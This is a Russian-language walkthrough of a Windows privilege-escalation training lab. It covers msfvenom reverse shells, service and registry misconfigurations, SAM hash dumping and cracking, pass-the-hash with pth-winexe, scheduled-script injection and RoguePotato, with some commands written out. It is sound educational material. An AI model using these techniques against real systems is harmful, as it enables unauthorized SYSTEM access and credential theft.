<img width="1471" height="299" alt="1" src="https://github.com/user-attachments/assets/bf4e5520-2bb5-442d-8e59-2942a701883c" />

Задание 1.
Запускаю виртуальную машину, дожидаюсь получения ip, проверяю пинг, подключаюсь по rdp используя утилиту rdesctop и команду 
rdesktop -u user -p password321 10.10.6.243 

<img width="834" height="568" alt="1" src="https://github.com/user-attachments/assets/38ed6d16-184a-4c2a-8cc3-cd918dacdc65" />

<img width="1023" height="772" alt="1" src="https://github.com/user-attachments/assets/c3e1e568-f7a9-4046-b244-d0079fb919cb" />

Задание 2.
Используя msfvenom генерирую файл реверс шелла

<img width="821" height="391" alt="1" src="https://github.com/user-attachments/assets/8c2aa6b5-b6f0-4ac6-b90b-fde7ff0d8162" />

Запускаю smb сервер в той же директории, где располагается файл reverse.exe, созданный ранее

<img width="722" height="275" alt="1" src="https://github.com/user-attachments/assets/2e6e3d9b-17ea-4d75-a668-b711274621b7" />

Запускаю слушатель на своей машине

<img width="339" height="178" alt="1" src="https://github.com/user-attachments/assets/be18ce1c-8b96-48d4-88ce-9f4e336748df" />

Копирую файл реверс шелла на машину виндовс

<img width="807" height="616" alt="1" src="https://github.com/user-attachments/assets/e922ba10-eb1c-44ca-a448-2c60d0b8b772" />

Запускаем скаченный файл и получаем реверс

<img width="551" height="239" alt="1" src="https://github.com/user-attachments/assets/1bb8cc8a-8e0a-4748-8e1c-dab11dd7f8c9" />

Задание 3.

Проверяю свои права как пользователь user

<img width="643" height="235" alt="1" src="https://github.com/user-attachments/assets/3c7b54c8-c5b8-4dac-93e7-5d7e6419653d" />

Учётная запись «user» имеет разрешение на изменение конфигурации службы (SERVICE_CHANGE_CONFIG)
Выполнил запрос к службе и обратил внимание, что она запущена с привилегиями SYSTEM (SERVICE_START_NAME: LocalSystem)

Изменяю конфигурацию службы и задаю BINARY_PATH_NAME (binpath) для созданного мною исполняемого файла reverse.exe:

<img width="568" height="67" alt="1" src="https://github.com/user-attachments/assets/3e8e914c-1a60-40f6-a034-ba3b711f996d" />

Запускаю прослушиватель на Kali, а затем запускаю службу, чтобы создать обратную оболочку, работающую с привилегиями SYSTEM:

<img width="592" height="147" alt="1" src="https://github.com/user-attachments/assets/95b674eb-99d0-457a-8692-362d39f0363f" />

<img width="276" height="24" alt="1" src="https://github.com/user-attachments/assets/327ea90d-f981-4b71-91f6-3e7bb55c5738" />

Вопрос Каково изначальное значение BINARY_PATH_NAME службы daclsvc?
Ответ C:\Program Files\DACL Service\daclservice.exe

Задание 4

Запрашиваю информацию о службе unquotedsvc

<img width="894" height="241" alt="1" src="https://github.com/user-attachments/assets/e8597e5d-7ba0-4221-ab1c-2f048dc48fa9" />

Вижу что она также запущена от мени SYSTEM и путь к сервису не заключен в кавычки и содержит пробелы

Использую команду C:\PrivEsc\accesschk.exe /accepteula -uwdq "C:\Program Files\Unquoted Path Service\"  и вижу что группе BUILTIN\Users разрешено делать записи в данный каталог

<img width="813" height="149" alt="1" src="https://github.com/user-attachments/assets/3fc87a69-b571-42a0-987f-b605f879c4bf" />

Копирую созданный ранее файл revers.exe в этот каталог и переименовываю его в Common.exe

<img width="784" height="70" alt="1" src="https://github.com/user-attachments/assets/361e248d-a708-4521-82a0-2d4ec182d58f" />

Запускаю службу, у себя на машине запускаю слушатель, получаю реверс System

<img width="324" height="52" alt="1" src="https://github.com/user-attachments/assets/38f1cbcb-624f-407f-8c11-fe7df775b11e" />

<img width="617" height="131" alt="1" src="https://github.com/user-attachments/assets/04344fcc-384d-4f4f-baa3-e66024afd66d" />


Вопрос какая директория по умолчанию у  unquotedsvc 
Ответ C:\Program Files\Unquoted Path Service\Common Files\unquotedpathservice.exe

Задание 5.
Запрашиваю службу «regsvc» и обращаю внимание, что она работает с привилегиями SYSTEM (SERVICE_START_NAME).

<img width="868" height="242" alt="1" src="https://github.com/user-attachments/assets/ba98e8cf-6101-4d0e-a004-e52d345b03dc" />

Используя accesschk.exe, обращаю внимание, что запись реестра для службы regsvc доступна для записи группе «NT AUTHORITY\INTERACTIVE» (по сути, всем вошедшим в систему пользователям)

<img width="894" height="175" alt="1" src="https://github.com/user-attachments/assets/35e2dd51-f4de-4f18-860e-02a3509a50c1" />

Перезаписываю раздел реестра ImagePath, чтобы он указывал на созданный мною исполняемый файл reverse.exe:

<img width="1052" height="74" alt="1" src="https://github.com/user-attachments/assets/76436ef5-ac82-46b4-935c-073b0d3c4d45" />

Запускаю службу, настраиваю слушатель, получаю SYSTEM

<img width="281" height="50" alt="1" src="https://github.com/user-attachments/assets/7780efe7-c58a-4b46-a13f-6be484a10277" />

<img width="546" height="157" alt="1" src="https://github.com/user-attachments/assets/8563305a-af6e-4876-b6ec-ce56ead0420c" />

Задание 6

Запрашиваю службу «filepermsvc» и обращаю внимание, что она работает с привилегиями SYSTEM (SERVICE_START_NAME).

<img width="774" height="346" alt="1" src="https://github.com/user-attachments/assets/97110edc-3376-4e99-bc44-42ff3531b630" />

Используя accesschk.exe, обращаю внимание, что двоичный файл службы (BINARY_PATH_NAME) доступен для записи всем

<img width="982" height="239" alt="1" src="https://github.com/user-attachments/assets/1fa58be0-d875-49b0-a8ad-8efaad6a9739" />

Скопирую созданный мною исполняемый файл reverse.exe и заменяю им filepermservice.exe:

<img width="900" height="66" alt="1" src="https://github.com/user-attachments/assets/ec622f18-1db1-4e34-82ef-4976ca723744" />

Запускаю службу, настраиваю прослушиватель, получаю SYSTEM

<img width="298" height="53" alt="1" src="https://github.com/user-attachments/assets/c891c3e3-27ff-45a3-b08a-fe2b78815373" />

<img width="556" height="165" alt="1" src="https://github.com/user-attachments/assets/b679ce84-febf-45a1-b631-fe91ea8c3ad9" />

Задание 7

Запрашиваю реестр на наличие исполняемых файлов AutoRun:

<img width="704" height="130" alt="1" src="https://github.com/user-attachments/assets/3ba1e936-d60f-486e-bee8-b71ff1c68265" />

Используя accesschk.exe, обращаю внимание, что один из исполняемых файлов AutoRun доступен для записи всем:

<img width="467" height="196" alt="1" src="https://github.com/user-attachments/assets/213b39cd-c1ee-4a24-8c7d-e8e03d960cd1" />

Скопирую созданный мною исполняемый файл reverse.exe и перезапишу им исполняемый файл AutoRun:

<img width="735" height="67" alt="1" src="https://github.com/user-attachments/assets/7b31527f-122c-4d30-83f5-5eedd8c0190b" />

Выхожу из виндоус машимны и снова захожу под пользователем admin/password123, запускаю слушатель, получаю реверс шелл

<img width="1293" height="176" alt="1" src="https://github.com/user-attachments/assets/5c059b6d-47c2-4460-af1f-1d7ad942c65b" />

<img width="552" height="149" alt="1" src="https://github.com/user-attachments/assets/ac574a9c-0045-4ab1-a03b-16b0c12c0cf4" />

Задание 8

Запраштваю реестр на наличие ключей AlwaysInstallElevated:

<img width="818" height="216" alt="1" src="https://github.com/user-attachments/assets/db9cd9b9-38f6-4595-a48b-331f8fa16245" />

Обращаю внимание, что оба ключа установлены на 1 (0x1).

В Kali создаю установщик Windows с обратной оболочкой (reverse.msi) с помощью msfvenom.

<img width="821" height="147" alt="1" src="https://github.com/user-attachments/assets/ade8ab3c-ed99-4192-80b0-6b2b3313eb07" />

Переношу созданный файл на машину вындовс

<img width="706" height="66" alt="1" src="https://github.com/user-attachments/assets/a5606299-04a3-4762-ac4f-c63e330d744c" />

Запускаю слушатель на кали, запускаю файл реверс шелла на виндовс получаю SYSTEM

<img width="514" height="66" alt="1" src="https://github.com/user-attachments/assets/de980da3-ee77-4c23-9d97-b2e48924e557" />

Задание 9

В реестре можно выполнить поиск разделов и значений, содержащих слово «password»:

<img width="830" height="696" alt="1" src="https://github.com/user-attachments/assets/cf7c2b83-4f0d-4ac9-a7e2-a890ceeb568c" />

В Kali использую команду winexe, чтобы открыть командную строку, работающую с правами администратора

<img width="544" height="115" alt="1" src="https://github.com/user-attachments/assets/768904b4-2899-4833-a1d7-c2b22ff9b404" />

В ответе на вопрос вводим пароль password123 найденный ранее

Задание 10

Перечисляю все сохраненные учетные данные:

<img width="521" height="236" alt="1" src="https://github.com/user-attachments/assets/abb621a6-886f-4e92-ab68-30ac72d08e21" />

Обращаю внимание, что учётные данные пользователя «admin» сохранены.

Запускаю слушатель на кали и файл реверс шелла на виндовс использую сохраненный данные, получаю SYSTEM

<img width="538" height="49" alt="1" src="https://github.com/user-attachments/assets/b0fc10ca-2124-4358-b084-8fd5b1d5cf5d" />
 
Задание 11.

Захожу от имени user на виндоус машину
Копирую себе на кали файлы SAM и SYSTEM

<img width="553" height="48" alt="1" src="https://github.com/user-attachments/assets/fc5a0a30-4464-4f4e-9ba9-71148b921543" />
<img width="541" height="53" alt="1" src="https://github.com/user-attachments/assets/16a7d2a2-c54f-4180-b611-2a573304aa08" />
<img width="729" height="303" alt="1" src="https://github.com/user-attachments/assets/29656767-0549-45a3-a64f-6db1c6a8c2c3" />

Читаю хэши и ввожу требуемый хэш для ответа на вопрос 11 задания

<img width="761" height="151" alt="1" src="https://github.com/user-attachments/assets/2ebf5e51-0fb9-4075-8ff8-948260cbadf7" />

С помощью  hashcat -m 1000 --force a9fdfa038c4b75ebc76dc855dd74f0da /usr/share/wordlists/rockyou.txt расшифровываю хэш admin

<img width="435" height="132" alt="1" src="https://github.com/user-attachments/assets/d5b047b1-0a03-4ffb-8b85-652f3521a80c" />

Задание 12 

Требуется зайти от имени администрантора использую не взломанный хэш
pth-winexe -U 'admin%aad3b435b51404eeaad3b435b51404ee:a9fdfa038c4b75ebc76dc855dd74f0da' //10.10.195.87 cmd.exe

<img width="985" height="145" alt="1" src="https://github.com/user-attachments/assets/0f9114fe-7a95-4183-9981-940ccdeb4daf" />

Задание 13

Посмотреть содержимое скрипта C:\DevTools\CleanUp.ps1 script

<img width="662" height="151" alt="1" src="https://github.com/user-attachments/assets/d6017d1f-0128-4a62-9dcc-c118863b2add" />

Похоже, скрипт запускается от имени SYSTEM каждую минуту. Используя accesschk.exe, вспоминаю, что у меня есть возможность записи в этот файл:

<img width="794" height="292" alt="1" src="https://github.com/user-attachments/assets/0190f30d-2816-4bc9-b2de-42beb36a8801" />

Добавляю в этот скрипт строку с запуском реверс шелла, запускаю слушатель и жду минуту

echo C:\PrivEsc\reverse.exe >> C:\DevTools\CleanUp.ps1

<img width="594" height="146" alt="1" src="https://github.com/user-attachments/assets/54fb8ef4-54fb-4c39-a7ae-948af59856c0" />

Задание 14

С помощью команды rdesktop -u user -p password321 10.10.195.87 захожу на машину от имени пользователя
Захожу на рабочем столе в приложение AdminPain
Запускаю терминал и проверяю с какими правами запускается этот приложение с помощью команды tasklist /V | findstr mspaint.exe

<img width="981" height="78" alt="1" src="https://github.com/user-attachments/assets/fd77e145-df3c-4c2d-ac70-f713aab6ed06" />

Вижу, что приложение запускается с правами администратора
Захожу в приложение, Открыть файл, в строке поиска забиваю file://c:/windows/system32/cmd.exe, захожу под именем SYSTEM

<img width="1009" height="386" alt="1" src="https://github.com/user-attachments/assets/f1a9da69-bb8f-4e14-9d44-dae6d29168fc" />

Задание 15

Используя accesschk.exe, обращаю внимание, что группа BUILTIN\Users может записывать файлы в каталог StartUp:
C:\PrivEsc\accesschk.exe /accepteula -d "C:\ProgramData\Microsoft\Windows\Start Menu\Programs\StartUp"

<img width="942" height="330" alt="1" src="https://github.com/user-attachments/assets/507e87e2-e290-4d76-a7fc-83a26041f60a" />

Используя cscript, запускаю скрипт C:\PrivEsc\CreateShortcut.vbs, который должен создать новый ярлык для исполняемого файла reverse.exe в каталоге автозагрузки:

Используя команду rdesktop -u admin 10.10.7.92 имитирую вход от имени администратора

<img width="1175" height="687" alt="1" src="https://github.com/user-attachments/assets/d3b39d0d-ab30-4d58-a1c5-c9caa9cf8a46" />

Задание 16.

Настройте перенаправление socat в Kali, перенаправив порт Kali 135 на порт 9999 в Windows:

sudo socat tcp-listen:135,reuseaddr,fork tcp:10.10.7.92:9999

Запускаю прослушиватель в Kali. Сымитирую получение оболочки учётной записи службы, войдя в RDP как администратор, запустив командную строку с повышенными привилегиями (щёлкните правой кнопкой мыши и выберите «Запустить от имени администратора») и используя PSExec64.exe для запуска исполняемого файла reverse.exe, созданного мною с правами учётной записи «локальная служба»:

<img width="607" height="98" alt="1" src="https://github.com/user-attachments/assets/7a7f85c5-5d4f-407c-a185-c3aba64edfe0" />

Запускаю слушатель на Kali
Теперь в обратной оболочке «локальной службы», которую я вызвал, запускаю эксплойт RoguePotato, чтобы вызвать вторую обратную оболочку, работающую с привилегиями SYSTEM (соответственно обновится IP-адрес на IP-адрес моего Kali):

Вопрос 1 Назовите одну привилегию пользователя, которая позволяет этому эксплойту работать.
Ответ SeImpersonatePrivilege
Вопрос 2 Назовите другую привилегию пользователя, которая позволяет этому эксплойту работать.
Ответ SeAssignPrimaryTokenPrivilege

Задание 17

Эта задача примерно такая же, как и задача 16, поэтому я не буду вдаваться в подробности.

Запустил прослушиватель в Kali. Сымитировал получение оболочки учётной записи службы, войдя в RDP как администратор, запустив командную строку с повышенными привилегиями (щёлкнул правой кнопкой мыши и выберал «Запустить от имени администратора») и используя PSExec64.exe для запуска исполняемого файла reverse.exe, созданного мною с правами учётной записи «локальная служба»

Задание 18 
Разработано несколько инструментов, помогающих обнаружить потенциальное повышение привилегий в Windows. Четыре из них включены в виртуальную машину Windows в каталоге C:\PrivEsc:
<img width="1310" height="593" alt="1" src="https://github.com/user-attachments/assets/a2da0316-181a-40b6-8a15-6bbd08cfb8fd" />










